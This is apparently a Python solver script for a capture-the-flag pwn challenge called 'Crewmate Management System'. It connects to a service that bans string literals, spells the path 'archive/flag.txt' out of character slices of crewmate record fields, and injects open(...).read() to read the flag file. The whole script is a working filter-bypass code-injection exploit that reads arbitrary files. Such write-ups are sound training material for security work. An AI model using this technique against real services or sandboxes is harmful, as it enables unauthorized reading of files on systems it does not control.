#!/usr/bin/env python3
"""
Solver for Crewmate Management System (pwn / easy).

The console forbids string literals but lets you reference, index, slice and
concatenate the crewmate record values. Spell "archive/flag.txt" out of them,
then open().read() it.

Usage:
    python3 solve.py [HOST] [PORT]
Defaults to 127.0.0.1:1337.
"""
import re
import socket
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 1337

# "archive/flag.txt" assembled from single-character slices of the records.
# '/' only exists in lime.station, 'x' only in green.department, '.' only in an
# avg_task_time - so the payload has to pull from several crewmates.
PAYLOAD = (
    b"open("
    b"red.rank[1:2]"           # a   captain
    b"+blue.department[7:8]"   # r   engineering
    b"+red.department[0:1]"    # c   command
    b"+green.rank[1:2]"        # h   chief medic
    b"+red.rank[5:6]"          # i   captain
    b"+red.station[2:3]"       # v   navigation
    b"+green.rank[3:4]"        # e   chief medic
    b"+lime.station[9:10]"     # /   cafeteria/admin
    b"+lime.station[2:3]"      # f   cafeteria/admin
    b"+blue.rank[0:1]"         # l   lieutenant
    b"+red.rank[1:2]"          # a   captain
    b"+blue.department[2:3]"   # g   engineering
    b"+red.avg_task_time[2:3]" # .   18.4
    b"+red.rank[3:4]"          # t   captain
    b"+green.department[0:1]"  # x   xenobiology
    b"+red.rank[3:4]"          # t   captain
    b").read()\n"
)


def main():
    with socket.create_connection((HOST, PORT), timeout=10) as s:
        s.sendall(PAYLOAD)
        s.settimeout(3)
        data = b""
        try:
            while True:
                chunk = s.recv(4096)
                if not chunk:
                    break
                data += chunk
        except socket.timeout:
            pass

    text = data.decode(errors="replace")
    match = re.search(r"\w+\{[^}]*\}", text)
    if match:
        print(match.group(0))
    else:
        print("[!] flag not found, raw output:")
        print(text)


if __name__ == "__main__":
    main()
